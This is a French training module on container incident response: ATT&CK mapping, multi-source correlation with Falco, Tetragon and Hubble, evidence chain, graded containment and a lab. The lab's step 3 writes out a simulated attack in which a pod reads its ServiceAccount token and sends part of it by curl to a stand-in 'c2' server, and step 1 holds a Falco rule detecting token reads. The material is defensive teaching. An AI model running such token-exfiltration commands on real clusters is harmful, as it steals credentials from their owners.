# Module 6 : Détection, investigation et réponse à incident

<!-- ESSENTIEL:DEBUT -->
## 1. Le problème

Pourquoi ce sujet est-il important, et quel problème concret cherche-t-il à résoudre ?

## 2. L'intuition

> **À retenir**
> La détection se construit par scénarios et par corrélation, pas par un outil unique. Corrélez sur pod UID, cgroup, identifiant d'exécution et fenêtre UTC, en séparant les faits et en signalant les lacunes. Collectez avant de supprimer, confinez par paliers, testez le kill switch et écrivez une chronologie vérifiable.

## 3. La construction mentale

![Chaîne d'attaque et points de détection](assets/diagrams/chaine-attaque-detection.svg)

**Chemin de construction** — suivez ces étapes, puis revenez sur chaque mécanisme ci-dessous.

- **6.1 MITRE ATT&CK et scénarios de détection**
- **6.2 Corrélation multi-sources et chronologie**
- **6.3 Preuves, faux positifs et pièges de l'investigation**
- **6.4 Confinement gradué, kill switch et runbooks**

## 4. Le mécanisme réel

### 6.1 MITRE ATT&CK et scénarios de détection

MITRE ATT&CK est une base de tactiques et de techniques d'attaquants, dont une matrice dédiée aux conteneurs. Elle sert à structurer la couverture : pour chaque technique, on note la source qui la voit, la règle qui alerte, le test négatif qui vérifie l'absence de faux positif et l'angle mort qui reste. Une technique n'est pas une règle : plusieurs signaux peuvent la couvrir, ou aucun. Un **TTP** (*Tactics, Techniques and Procedures*) décrit le mode opératoire d'un attaquant ; un **IoC** (*Indicator of Compromise*) est un artefact observable comme un hash, une adresse IP ou un nom de domaine, qui se périme vite ; un **IoA** (*Indicator of Attack*) est un comportement suspect, plus robuste au changement d'outil. Une détection mature privilégie les IoA et utilise les IoC comme enrichissement.

Parmi les tactiques pertinentes pour les conteneurs, on retrouve l'accès initial par image piégée ou service exposé, l'exécution de shell ou de binaire téléchargé, la persistance par cron, sidecar ou jeton, l'élévation de privilèges par pod privilégié ou montage de l'hôte, l'évasion par manipulation des journaux ou des namespaces, l'accès aux crédentiels par lecture de secrets ou de fichiers sensibles, la découverte par balayage réseau ou DNS, le mouvement latéral par jeton ou Service, la collecte et l'exfiltration par envoi HTTP ou DNS, et l'impact par minage ou destruction. Ces tactiques se recoupent : un shell peut être une exécution, une évasion et un mouvement latéral selon le contexte. La matrice doit donc être lue comme une carte de signaux, pas comme une liste de cases à cocher.

Les scénarios de détection combinent plusieurs sources. Un **shell ou reverse shell** est vu par Falco et par une politique d'exécution Tetragon, tandis que la connexion sortante apparaît dans Hubble ; un `kubectl exec` légitime et une maintenance déclenchent les mêmes signaux, d'où l'importance du parent, de l'utilisateur, du pod et de la destination. Un **crypto-minage** se repère par un CPU anormal, un binaire non signé ou renommé, une connexion vers un pool et un téléchargement ; le nom du binaire ne suffit pas. Un **pod privilégié ou une évasion** doit d'abord être bloqué par l'admission, puis détecté au runtime par les capacités, les montages de l'hôte, `nsenter` ou l'usage de `/proc`. Un **mouvement latéral** par jeton de ServiceAccount peut utiliser un trafic réseau légitime en L3/L4 : il faut l'audit Kubernetes, l'identité et une ligne de base comportementale. Une **exfiltration** par DNS ou HTTP est aidée par Hubble L7/DNS, mais un tunnel chiffré exige des métriques de volume et l'analyse des destinations.

Le piège commun à tous ces scénarios est de chercher un produit unique qui détecterait tout. Falco ne voit pas les verdicts réseau, Hubble ne voit pas les fichiers, Tetragon ne corrèle pas seul l'audit Kubernetes, et les journaux applicatifs ne voient pas les appels système. La valeur vient de la composition et des tests négatifs : chaque scénario doit avoir un cas qui déclenche, un cas légitime qui ne déclenche pas et un cas voisin qui déclenche encore, sinon la détection n'est ni fiable ni maintenable. Un scénario sans test négatif produit des alertes que l'équipe apprend à ignorer ; un scénario sans test positif donne une fausse assurance.

### 6.2 Corrélation multi-sources et chronologie

La corrélation joint des événements de sources différentes par des clés stables et une fenêtre temporelle. Falco apporte des règles comportementales sur les processus, fichiers et appels système, avec un risque de transport et de faux positifs. Tetragon apporte des hooks précis, des actions noyau et des événements structurés avec identifiant d'exécution. Hubble et Cilium apportent les flux, verdicts, DNS et L7. L'audit Kubernetes apporte les appels API, les `exec`, les changements de spécifications, les créations de jetons. Les métriques et journaux applicatifs apportent le contexte métier. Aucune source n'est complète ; chacune a sa force, sa limite et ses clés utiles.

Les clés de jointure robustes sont le namespace et l'UID de pod, l'identifiant de conteneur, le PID hôte, l'identifiant d'exécution de Tetragon, l'adresse IP à un instant donné et surtout une fenêtre UTC. Les noms de pods et les adresses IP se recyclent : il faut conserver l'UID et l'heure. Les nœuds doivent être synchronisés par NTP ou chrony, car quelques secondes de décalage suffisent à casser une jointure. Une chronologie se construit en listant chaque événement avec son horodatage UTC, sa source, son acteur et sa preuve ; les événements perdus doivent être signalés comme lacunes. Deux capteurs qui voient la même action ne font pas deux faits indépendants : on déduplique par clé stable et on compte une action avec deux preuves.

Un exemple de chronologie illustre la méthode. À 06:12:01 UTC, Falco signale la lecture d'un jeton de ServiceAccount par `cat` dans un pod suspect. À la même seconde, Tetragon observe l'exécution de `curl` par un shell parent dans le même pod. À 06:12:02, Hubble montre un flux autorisé vers un nom interne résolu en DNS. À 06:12:05, après application d'une quarantaine réseau, Hubble montre un verdict `DROPPED` vers la même destination, tandis que le pod reste `Running`. Cette suite d'événements raconte une progression : accès à un secret, préparation d'un outil, tentative de sortie, confinement. La chronologie distingue ce qui est prouvé par un capteur, ce qui est déduit et ce qui reste inconnu.

Les pièges de corrélation sont l'utilisation de l'IP seule, du nom de pod recyclé ou du PID comme clé unique, et la tentation de combler les trous par hypothèse. Une alerte Falco et un événement Tetragon sur le même `execve` ne sont pas deux confirmations indépendantes ; ils partagent la même action. À l'inverse, une lecture de jeton et une connexion sortante à quelques secondes d'intervalle sont deux faits différents qui, reliés par le pod et la fenêtre, deviennent une intention probable. La règle pratique est de séparer les faits, les sources et le niveau de confiance, puis de formuler la conclusion avec la prudence correspondante. Un rapport d'incident qui surinterprète une corrélation perd sa valeur au premier contre-interrogatoire.

### 6.3 Preuves, faux positifs et pièges de l'investigation

Un conteneur est éphémère. Supprimer un pod détruit sa couche inscriptible, ses journaux locaux et une partie de son état ; le recréer peut effacer les traces avant qu'elles n'aient été collectées. L'ordre de volatilité guide la collecte : d'abord la mémoire et les processus, puis les spécifications du pod, les journaux et événements, les flux Hubble, l'audit Kubernetes et enfin les images. Pour chaque artefact, on note la source, la commande ou l'export utilisé, l'heure UTC, la taille, l'opérateur et une empreinte SHA-256. Les secrets, jetons et données clients sont masqués dans le rapport, mais l'original reste conservé sous accès restreint avec une durée de conservation définie.

La **chaîne de preuve** relie le prélèvement à la restitution. Elle comprend l'identité du collecteur, l'horodatage, l'empreinte, l'emplacement d'archive et le niveau d'accès. Un journal copié sans source, sans heure UTC ni hash est contestable ; une capture d'écran sans contexte ne prouve pas qu'un contrôle a fonctionné. Les preuves doivent être stockées dans un système immuable ou versionné, et la restauration doit être testée. Un export SIEM filtré par une requête de recherche incomplète ne remplace pas l'export complet de la période : il faut documenter la requête et le périmètre. Enfin, le rapport d'incident sépare ce qui est factuel, ce qui est interprété et ce qui reste à confirmer.

Les faux positifs viennent souvent d'activités légitimes : `kubectl exec` d'exploitation, sauvegardes, sondes de supervision, images de débogage, scripts de maintenance. Ils se traitent par des exceptions étroites portant sur le binaire, le namespace, l'image, le parent ou le chemin, jamais par une désactivation globale. En cas de désaccord entre sources, on privilégie celle qui est la plus proche de l'action : Tetragon pour une exécution, Hubble pour un refus réseau, l'audit Kubernetes pour un changement d'objet. On compare les horodatages et on documente l'écart. Le taux de faux positifs est un indicateur de santé : s'il grimpe, la confiance des équipes baisse et les vraies alertes finissent par être ignorées.

L'analogie de l'enquête sur une scène jetable résume le module. Falco voit les gestes dans la pièce, Tetragon les badges et les hooks, Hubble les portes. L'enquêteur fige les images avant que la pièce ne disparaisse, reconstitue la chronologie, puis ferme les portes sans brûler la pièce. Tuer un processus ou supprimer un pod peut être nécessaire, mais seulement après avoir collecté ce qui doit l'être et décidé ce qui doit être prouvé. Sur un hedge fund, un incident peut toucher un moteur de marché, une clé courtier ou des données clients : la réponse doit être rapide, graduée et documentée en UTC, avec des preuves exploitables par la direction des risques et, le cas échéant, le régulateur.

### 6.4 Confinement gradué, kill switch et runbooks

Le confinement n'est pas une action unique mais une échelle. Au premier palier, on observe : Falco et Tetragon en `Post`, alertes horodatées, aucune action sur le flux. Au deuxième, on isole le réseau du pod par une politique de quarantaine ciblée ; Hubble prouve le refus, le pod reste `Running` et les preuves sont préservées. Au troisième, on révoque l'identité ou les jetons du ServiceAccount et on vérifie que les appels API échouent. Au quatrième, on neutralise le processus par un `Sigkill` ciblé ou une action équivalente, après collecte. Au cinquième, on coupe le workload ou le nœud, avec le risque de perdre des preuves. Le **kill switch** global, qui arrête un namespace ou applique une politique cluster-wide, est un dernier recours testé, limité par label et réversible, avec un journal de décision.

Une règle d'or résume la graduation : ne tuez pas un processus si préserver la preuve et couper le réseau suffisent ; ne laissez pas une exfiltration continuer le temps de « tout collecter ». Le bon palier dépend de la vitesse de l'attaque, de la sensibilité de l'actif et de la qualité des preuves déjà collectées. Une décision de confinement doit être prise avec des seuils connus d'avance, par un rôle identifié, et consignée avec l'heure UTC, l'acteur, l'action, la source et le fichier de preuve. Le **runbook** versionne la procédure : triage, rôles, critères de sortie, collecte, confinement, éradication, restauration, post-mortem. Un runbook jamais rejoué en exercice ne résiste pas à trois heures du matin.

Un incident de trading se joue en minutes : une politique de quarantaine prête, un canal de communication hors bande, un journal de décisions horodaté, une personne habilitée à décider et une procédure de retour arrière. Le TP du module simule une chaîne d'attaque avec vol de jeton et tentative d'exfiltration, déclenche Falco, Tetragon et Hubble, collecte les preuves, confine sans détruire le pod, puis rédige un rapport en UTC. C'est l'occasion de vérifier que les capteurs se complètent, que les alertes sont dédupliquées, que la preuve de refus est exportée et que le confinement peut être levé proprement. Un exercice réussi n'est pas celui où tout s'arrête, c'est celui où l'on peut expliquer ce qui s'est passé, ce qui a été prouvé et ce qui reste incertain.

## 5. L'application

**Objectifs du chapitre**

- simuler vol de jeton et exfiltration, détecter avec Falco, Tetragon et Hubble, collecter, confiner sans détruire, rapporter en UTC.

**Mise en pratique guidée**

- **6.6 TP 6 : Chaîne d'attaque simulée, détection croisée, confinement et rapport** — simuler vol de jeton et exfiltration, détecter avec Falco, Tetragon et Hubble, collecter, confiner sans détruire, rapporter en UTC.
  - Étapes : Étape 1 : Cluster, Cilium/Hubble, Tetragon et Falco · Étape 2 : Cible, attaquant et collecte de référence · Étape 3 : Simuler la chaîne d'attaque · Étape 4 : Détection croisée et collecte

## 6. La vérification

1. Pourquoi faut-il collecter les preuves avant de supprimer un pod, et quels artefacts sont les plus volatils ?
2. Comment corréler Falco, Tetragon et Hubble sans compter deux fois le même fait, et quelles clés utilisez-vous ?
3. Quelle différence entre IoC et IoA, et pourquoi privilégier un IoA pour détecter un attaquant qui change d'outil ?
4. Donnez deux pièges d'un kill switch et les contrôles qui les réduisent.
5. Que doit contenir une chronologie d'incident exploitable par un audit ou un régulateur ?

<details><summary>Réponses</summary>

1. Un pod supprimé emporte couche inscriptible, processus et souvent journaux ; une recréation efface l'état. Les plus volatils sont mémoire/processus et état runtime, puis specs, logs, événements, flux Hubble et audit K8s. Chaque prélèvement est horodaté UTC, sourcé, hashé, à accès restreint.
2. En notant la source de chaque fait, le pod UID, le conteneur, le PID/`exec_id` et une fenêtre UTC ; une action vue par deux capteurs est une confirmation, pas deux événements. On synchronise les horloges par NTP et on documente les événements perdus.
3. L'IoC est un artefact (hash, IP, nom) qui change dès que l'attaquant recycle son outil ; l'IoA décrit un comportement (lecture de jeton SA, exec suspect, sortie anormale) qui reste vrai si le binaire est renommé. L'IoA a plus de faux positifs : ligne de base et exceptions étroites.
4. Un kill switch trop large coupe un namespace ou un moteur ; non testé, il échoue ou bloque le rollback ; il peut détruire des preuves. Contrôles : portée label/namespace, double validation ou break-glass journalisé, tests canari, désactivation immédiate, journal de décision.
5. Une suite horodatée UTC avec source, acteur, action, pod/ressource, confiance, fichier de preuve et hash ; la décision et l'heure de chaque confinement ; les événements perdus, écarts horlogers, accès et rétention. Sans source ni UTC, le rapport n'est pas défendable.

</details>
<!-- ESSENTIEL:FIN -->

<!-- DETAIL:DEBUT -->
## 6.0 Comprendre les concepts

> **Prérequis et vocabulaire**
> Modules 3, 4 et 5 lus : Falco, `TracingPolicy`, Cilium, Hubble. TP : `kind`, `helm`, `kubectl`, `cilium`, `jq`, 6 Go de RAM, 1 nœud kind, `netshoot`.

| Terme | Définition précise | Piège ou confusion |
|---|---|---|
| **MITRE ATT&CK** | Base de tactiques et techniques d'attaquants, dont une matrice conteneurs. | Une technique n'est pas une règle : plusieurs signaux ou aucun. |
| **TTP / IoC / IoA** | TTP : mode opératoire. IoC : artefact (hash, IP, nom). IoA : comportement suspect. | IoC se périme vite ; un IoA choisi survit au changement d'outil. |
| **Triage** | Qualification rapide : vrai/faux positif, gravité, périmètre, action. | Confondre « alerte reçue » et « incident confirmé ». |
| **Chaîne de preuve** | Artefacts horodatés, hashés et traçables, du prélèvement à la restitution. | Un journal copié sans source, heure UTC ni hash est contestable. |
| **Confinement** | Isolement réseau, révocation d'identité, gel du workload. | Supprimer le pod détruit la preuve et peut déclencher une recréation. |
| **Kill switch** | Arrêt d'urgence testé (quarantaine, `Sigkill` ciblé, coupure de namespace). | Non testé, c'est une intention ; prévoir le retour arrière. |
| **Runbook** | Procédure versionnée : rôles, étapes, critères de sortie, rollback. | Non rejoué en exercice, il ne résiste pas à 3 h du matin. |
| **Chronologie UTC** | Événements horodatés en UTC avec source et niveau de confiance. | Mélanger heures locales, logs app et alertes sans normalisation. |

**Analogie.** Un incident est une **enquête sur une scène de crime jetable**. Falco voit les gestes dans la pièce (processus, fichiers), Tetragon les badges (hooks noyau), Hubble les portes (réseau). L'enquêteur fige les images avant la disparition du pod, reconstitue la chronologie, puis **ferme les portes sans brûler la pièce**.

**Enjeu hedge fund.** Un incident peut toucher un moteur de marché, une clé courtier ou des données clients. La réponse doit être rapide, graduée et prouvable : pas de suppression prématurée de preuves, pas de coupure de la salle sans décision humaine, pas de rapport sans UTC. DORA/NIS2 exige les traces de détection, décision et confinement.

## 6.1 MITRE ATT&CK pour conteneurs

| Tactique | Techniques typiques | Signaux eBPF / Kubernetes |
|---|---|---|
| Initial access | image piégée, service exposé, exec non autorisé | pod suspect, audit K8s, exec conteneur |
| Execution | shell, script, binaire téléchargé | `execve`, parent inhabituel, arguments |
| Persistence | cron, sidecar, webhook, token | changements de specs, nouveaux workloads |
| Privilege escalation | pod privilégié, `hostPath`, capacités | `matchCapabilities`, montage hôte, `CAP_SYS_ADMIN` |
| Defense evasion | suppression logs, `unshare`, `ptrace`, démontage | accès logs, namespaces, signaux, `mount` |
| Credential access | secrets, `/etc/shadow`, variables d'environnement | lecture de fichiers sensibles, `openat` |
| Discovery | scan réseau, DNS, API | rafales connexions/DNS, `tcp_connect`, Hubble |
| Lateral movement | jeton, Service, pod voisin | nouvelle identité réseau, connexions internes |
| Collection / exfil | copie, envoi HTTP/DNS | volume sortant, destination inconnue |
| Impact | crypto-minage, saturation, destruction | processus gourmand, outil minier, effacement |

Les tactiques se recoupent. Votre matrice indique pour chaque technique **la source qui la couvre, la règle qui alerte, le test négatif et l'angle mort**. Une technique non couverte est une hypothèse de chasse, pas une case cochée.

## 6.2 Scénarios et compositions de détection

- **Shell et reverse shell** : Falco (`Terminal shell in container`) et une politique `execve` Tetragon voient le shell ; le reverse shell ajoute une connexion sortante (Hubble) et souvent `curl`/`nc`. Piège : `kubectl exec` légitime et maintenance déclenchent les mêmes signaux ; corrélez pod, parent, utilisateur, destination.
- **Crypto-minage** : CPU anormal, processus `xmrig` ou binaire non signé, connexion vers un pool, téléchargement. Piège : le binaire peut être renommé ; détectez aussi `/tmp`, le parent shell, le CPU et la destination.
- **Pod privilégié ou évasion** : Pod Security doit refuser les specs privilégiées ; en runtime, `CAP_SYS_ADMIN`, `hostPath`, `nsenter`, montage de `/proc` ou `/` hôte. Piège : une politique limitée à `execve` rate un conteneur qui exploite un binaire existant.
- **Mouvement latéral** : jeton de ServiceAccount utilisé pour lister des secrets ou joindre des Services internes inattendus. Piège : le trafic est légitime en L3/L4 ; il faut identité, audit K8s et ligne de base.
- **Exfiltration** : DNS ou HTTP ; Hubble L7/DNS aide, mais un tunnel chiffré exige métriques de volume et analyse de destination.

> **Erreur de débutant**
> Chercher un « produit » unique qui détecte tout. Falco ne voit pas les verdicts réseau, Hubble ne voit pas les fichiers, Tetragon ne corrèle pas seul l'audit K8s. La valeur vient de la **corrélation** et des tests négatifs.

## 6.3 Corrélation multi-sources

| Source | Force | Limite | Clés utiles |
|---|---|---|---|
| Falco | règles comportementales, fichiers, processus | transport/ring buffer, faux positifs, pas de blocage par défaut | temps, pod, conteneur, processus, cmdline |
| Tetragon | hooks précis, actions noyau, événements structurés | politiques à écrire, coût des hooks, portée | `exec_id`, pod, namespace, parent, fonction |
| Hubble / Cilium | flux, verdicts, DNS, L7 | pas de fichiers/processus, buffer fini | identité, IP, pod, verdict, heure |
| Audit K8s | appels API, exec, changements de specs | volume, activation/exclusion à cadrer | utilisateur, verbe, ressource, namespace |
| Métriques / logs app | contexte métier, requêtes | horloges, format, rétention | timestamp, trace id |

**Clés de jointure** : namespace + pod UID, conteneur, PID hôte, `exec_id` Tetragon, IP à un instant donné et **fenêtre UTC**. IP et noms se recyclent : notez pod UID et heure. Synchronisez les nœuds (NTP/chrony) ; quelques secondes de décalage cassent une corrélation.

```text
06:12:01Z  Falco      lecture token SA (openat)     pod=attacker  proc=cat
06:12:01Z  Tetragon   execve /usr/bin/curl          pod=attacker  parent=sh
06:12:02Z  Hubble     ALLOWED attacker -> c2:80     DNS c2.ir-lab.svc
06:12:05Z  Hubble     DROPPED attacker -> c2:80     policy=quarantine
06:12:05Z  Cilium     confinement appliqué          pod=attacker encore Running
```

Deux capteurs qui voient la même action ne font pas deux faits indépendants. Notez les **événements perdus** (compteurs de drops) : une chronologie incomplète doit le dire.

## 6.4 Preuves, faux positifs et pièges

**Collecter avant de détruire.** Le conteneur est éphémère : supprimer un pod détruit la couche inscriptible et les logs locaux. Ordre de volatilité : mémoire/processus, specs du pod, logs et événements, flux Hubble, audit K8s, images. Pour chaque artefact : source, commande, heure UTC, hash SHA-256, accès restreint. Masquez jetons, mots de passe et données client dans le rapport.

**Faux positifs.** Ils viennent de `kubectl exec` d'exploitation, sauvegardes, sondes et images de debug. Traitez-les par exceptions **étroites** (binaire, namespace, image, parent), jamais par désactivation globale. En cas de désaccord, privilégiez la source la plus proche de l'action (Tetragon pour un exec, Hubble pour un refus) et comparez les horodatages. Mesurez le taux : il détruit la confiance.

## 6.5 Confinement, kill switch, chronologie et runbooks

Le confinement est **gradué** : observez, isolez le réseau, révoquez l'identité, neutralisez le processus, puis coupez le workload ou le nœud.

| Palier | Mise en oeuvre | Preuve | Risque |
|---|---|---|---|
| Observation | `Post` / Falco seul | alertes horodatées | bruit, angle mort |
| Isolation réseau | quarantaine Cilium ciblant le pod | Hubble `DROPPED`, pod `Running` | flux légitimes si sélecteur large |
| Révocation identité | supprimer/rotation du ServiceAccount, jetons | appels API refusés | jetons déjà émis |
| Neutralisation | Tetragon `Sigkill` ciblé après capture | `SIGKILL`, code 137 | tue un processus légitime |
| Coupure workload/nœud | `cordon`, `drain`, arrêt du pod | état du nœud | perte de preuves |
| Kill switch global | politique cluster-wide, arrêt d'un namespace | décision, test rollback | impact trading |

Un kill switch doit être **testé**, limité par label/namespace, avec désactivation immédiate et journal de décision. Ne tuez pas un processus si préserver la preuve et couper le réseau suffit ; ne laissez pas une exfiltration continuer le temps de « tout collecter ». **Chronologie et runbook** : chaque ligne porte heure UTC (NTP), acteur, action, source et fichier de preuve. Le runbook couvre triage, rôles (incident commander, scribe, communication, juridique), collecte, confinement, éradication, restauration, post-mortem. Les seuils de décision sont connus d'avance.

> **En production / hedge fund**
> Un incident de trading se joue en minutes : politique de quarantaine prête, canal hors bande, journal de décisions horodaté. Testez l'isolation d'un pod de marché synthétique. Conservez les preuves hashées à accès restreint et préparez le récit DORA/NIS2 à partir de la chronologie UTC.

> **À savoir expliquer**
> Pourquoi il faut collecter avant de supprimer un pod ; comment corréler Falco, Tetragon et Hubble sans compter deux fois le même fait ; pourquoi un IoC se périme face à un IoA ; et pourquoi un kill switch doit être gradué, testé et réversible.

## 6.6 TP 6 : Chaîne d'attaque simulée, détection croisée, confinement et rapport

**Objectif** : simuler vol de jeton et exfiltration, détecter avec Falco, Tetragon et Hubble, collecter, confiner sans détruire, rapporter en UTC.

**Prérequis** : `kind`, `helm`, `kubectl`, `cilium`, `jq`, Docker/Podman, 6 Go de RAM, 1 nœud kind, images `nicolaka/netshoot` et `nginx:alpine`, noyau ≥ 5.8 avec BTF.

### Étape 1 : Cluster, Cilium/Hubble, Tetragon et Falco

```bash
cat > /tmp/ir-kind.yaml <<'YAML'
kind: Cluster
apiVersion: kind.x-k8s.io/v1alpha4
networking:
  disableDefaultCNI: true
  kubeProxyMode: "none"
  podSubnet: "10.244.0.0/16"
nodes:
  - role: control-plane
YAML
kind create cluster --name lab-ir --config /tmp/ir-kind.yaml
helm repo add cilium https://helm.cilium.io/
helm repo add tetragon https://helm.cilium.io/
helm repo add falcosecurity https://falcosecurity.github.io/charts
helm repo update
helm install cilium cilium/cilium -n kube-system \
  --set kubeProxyReplacement=true --set k8sServiceHost=lab-ir-control-plane \
  --set k8sServicePort=6443 --set ipam.mode=kubernetes \
  --set hubble.enabled=true --set hubble.relay.enabled=true
helm install tetragon tetragon/tetragon -n kube-system
cilium status --wait
kubectl -n kube-system rollout status ds/tetragon --timeout=180s
```

Créez la règle Falco et installez Falco :

```bash
cat > /tmp/ir-falco-values.yaml <<'YAML'
driver:
  kind: modern_ebpf
falco:
  json_output: true
customRules:
  ir-rules.yaml: |-
    - rule: IR Read ServiceAccount Token
      condition: >
        evt.type in (open, openat, openat2) and evt.is_open_read=true
        and fd.name contains "/var/run/secrets/kubernetes.io/serviceaccount/token"
        and container
      output: "IR token read (pod=%k8s.pod.name proc=%proc.name container=%container.name)"
      priority: CRITICAL
YAML
helm install falco falcosecurity/falco -n falco --create-namespace -f /tmp/ir-falco-values.yaml
kubectl -n falco rollout status ds/falco --timeout=180s
```

- Attendu : `cilium status --wait` sain, pods Tetragon et Falco `Running`. `fd.name contains ...` cible le jeton ; `container` exclut l'hôte. Vérifiez le chargement (`grep -i ir-rules` dans les logs Falco) ; les champs dépendent de la version.

### Étape 2 : Cible, attaquant et collecte de référence

```bash
kubectl create namespace ir-lab
kubectl -n ir-lab create sa attacker-sa
kubectl -n ir-lab run c2 --image=nginx:alpine --labels app=c2 --port=80
kubectl -n ir-lab expose pod c2 --name=c2 --port=80 --target-port=80
kubectl -n ir-lab run attacker --image=nicolaka/netshoot --labels app=attacker \
  --overrides='{"spec":{"serviceAccountName":"attacker-sa"}}' --command -- sleep 3600
kubectl -n ir-lab wait --for=condition=Ready pod/attacker pod/c2 --timeout=120s
kubectl -n ir-lab apply -f - <<'YAML'
apiVersion: cilium.io/v1alpha1
kind: TracingPolicyNamespaced
metadata:
  name: ir-curl-exec
spec:
  kprobes:
    - call: "sys_execve"
      syscall: true
      args:
        - index: 0
          type: "string"
      selectors:
        - matchArgs:
            - index: 0
              operator: "Postfix"
              values: ["/curl"]
          matchActions:
            - action: Post
YAML
```

- `c2` est le serveur de collecte (journal nginx) ; `attacker` a un ServiceAccount dédié et un jeton monté. La `TracingPolicyNamespaced` observe `curl` dans `ir-lab` sans bloquer et est en place avant l'attaque. Si `attacker` ne démarre pas, adaptez la commande à l'entrypoint.

### Étape 3 : Simuler la chaîne d'attaque

```bash
kubectl -n ir-lab exec attacker -- sh -c '
  nslookup c2.ir-lab.svc.cluster.local
  TOKEN=$(head -c 24 /var/run/secrets/kubernetes.io/serviceaccount/token)
  curl -s -o /dev/null "http://c2/leak?d=$TOKEN"
  echo exfil_code=$?'
kubectl -n ir-lab logs c2 --tail=5
```

- Attendu : `nslookup` résout `c2`, `exfil_code=0`, nginx logue `GET /leak?d=...`. Étapes : découverte, identifiants, C2, exfiltration. Seuls 24 caractères du jeton sont envoyés : ne le publiez pas, notez « tronqué, hash ».

### Étape 4 : Détection croisée et collecte

Dans des terminaux séparés, ou après les faits en relisant les buffers :

```bash
kubectl -n falco logs ds/falco -c falco --tail=200 | grep 'IR token read'
kubectl -n kube-system logs ds/tetragon -c export-stdout --tail=300 | grep -i 'curl\|attacker'
cilium hubble port-forward &
hubble observe --namespace ir-lab --last 100
```

- Attendu : Falco émet `IR token read` (CRITICAL) ; Tetragon montre `process_kprobe` pour `sys_execve` avec `/usr/bin/curl`, le pod `attacker` et le parent `sh` ; Hubble montre le flux `attacker -> c2:80` en `ALLOWED`.
- Test négatif : `kubectl -n ir-lab exec attacker -- sleep 1` ne produit pas d'événement Tetragon. Notez l'heure UTC de l'attaque et de la lecture.

Collectez les preuves avant toute action :

```bash
mkdir -p /tmp/ir-evidence
date -u +%Y-%m-%dT%H:%M:%SZ > /tmp/ir-evidence/collecte_utc.txt
kubectl -n ir-lab get pod attacker -o yaml > /tmp/ir-evidence/attacker-pod.yaml
kubectl -n ir-lab logs c2 > /tmp/ir-evidence/c2-nginx.log
kubectl -n falco logs ds/falco -c falco > /tmp/ir-evidence/falco.log
kubectl -n kube-system logs ds/tetragon -c export-stdout > /tmp/ir-evidence/tetragon.log
hubble observe --namespace ir-lab -o json --last 200 > /tmp/ir-evidence/hubble.json
sha256sum /tmp/ir-evidence/* > /tmp/ir-evidence/SHA256SUMS
```

- Fichiers horodatés et hashés ; conservez sources et heure de collecte, redigez les jetons dans le rapport.

### Étape 5 : Confiner sans détruire

```bash
kubectl -n ir-lab apply -f - <<'YAML'
apiVersion: cilium.io/v1alpha2
kind: CiliumNetworkPolicy
metadata:
  name: quarantine-attacker
spec:
  endpointSelector:
    matchLabels:
      app: attacker
  ingress: []
  egress: []
YAML
kubectl -n ir-lab exec attacker -- curl -s -m 3 http://c2/ || echo "egress_bloque=$?"
kubectl -n ir-lab get pod attacker -o wide
hubble observe --namespace ir-lab --verdict DROPPED --last 30
```

- `egress: []` et `ingress: []` activent le deny par défaut ; le pod `attacker` reste `Running`, fichiers et mémoire préservés. Attendu : `curl` échoue, Hubble montre `DROPPED` `attacker -> c2`, **confinement sans destruction**.
- Extension : `kubectl -n ir-lab delete sa attacker-sa` après capture révoque l'identité sans supprimer le pod ; ne supprimez le pod qu'après archivage. Un sélecteur large couperait des flux légitimes : vérifiez la cible et gardez `kubectl delete cnp quarantine-attacker` comme retrait.

### Étape 6 : Rapport, critères de réussite et nettoyage

Rédigez `/tmp/ir-evidence/rapport.md` : résumé, périmètre, chronologie UTC (heure, source, pod, action, preuve), ATT&CK, détections par source, faux positifs, confinement, hashes, angles morts, remédiation. Ajoutez un tableau avec une ligne Falco, une Tetragon (`execve /usr/bin/curl`) et une Hubble (`ALLOWED` puis `DROPPED`), puis :

```bash
date -u +%Y-%m-%dT%H:%M:%SZ >> /tmp/ir-evidence/rapport.md
sha256sum /tmp/ir-evidence/rapport.md >> /tmp/ir-evidence/SHA256SUMS
```

Critères : trois sources installées et corrélées avec pod et heure UTC ; preuves hashées ; confinement appliqué, `curl` refusé, preuve Hubble `DROPPED` ; pod toujours `Running` ; rapport UTC/ATT&CK/remédiation ; aucun jeton en clair.

```bash
kubectl delete namespace ir-lab --ignore-not-found
helm uninstall falco -n falco
helm uninstall tetragon -n kube-system
helm uninstall cilium -n kube-system
hubble observe --help >/dev/null 2>&1 || true
kill %1 2>/dev/null || true
kind delete cluster --name lab-ir
rm -f /tmp/ir-kind.yaml /tmp/ir-falco-values.yaml
```

Archivez rapport et preuves selon la rétention, puis supprimez le cluster. Vérifiez qu'aucun port-forward ne reste et que le namespace `falco` disparaît.

## 6.7 Quiz

1. Pourquoi faut-il collecter les preuves avant de supprimer un pod, et quels artefacts sont les plus volatils ?
2. Comment corréler Falco, Tetragon et Hubble sans compter deux fois le même fait, et quelles clés utilisez-vous ?
3. Quelle différence entre IoC et IoA, et pourquoi privilégier un IoA pour détecter un attaquant qui change d'outil ?
4. Donnez deux pièges d'un kill switch et les contrôles qui les réduisent.
5. Que doit contenir une chronologie d'incident exploitable par un audit ou un régulateur ?

<details><summary>Réponses</summary>

1. Un pod supprimé emporte couche inscriptible, processus et souvent journaux ; une recréation efface l'état. Les plus volatils sont mémoire/processus et état runtime, puis specs, logs, événements, flux Hubble et audit K8s. Chaque prélèvement est horodaté UTC, sourcé, hashé, à accès restreint.
2. En notant la source de chaque fait, le pod UID, le conteneur, le PID/`exec_id` et une fenêtre UTC ; une action vue par deux capteurs est une confirmation, pas deux événements. On synchronise les horloges par NTP et on documente les événements perdus.
3. L'IoC est un artefact (hash, IP, nom) qui change dès que l'attaquant recycle son outil ; l'IoA décrit un comportement (lecture de jeton SA, exec suspect, sortie anormale) qui reste vrai si le binaire est renommé. L'IoA a plus de faux positifs : ligne de base et exceptions étroites.
4. Un kill switch trop large coupe un namespace ou un moteur ; non testé, il échoue ou bloque le rollback ; il peut détruire des preuves. Contrôles : portée label/namespace, double validation ou break-glass journalisé, tests canari, désactivation immédiate, journal de décision.
5. Une suite horodatée UTC avec source, acteur, action, pod/ressource, confiance, fichier de preuve et hash ; la décision et l'heure de chaque confinement ; les événements perdus, écarts horlogers, accès et rétention. Sans source ni UTC, le rapport n'est pas défendable.

</details>
<!-- DETAIL:FIN -->
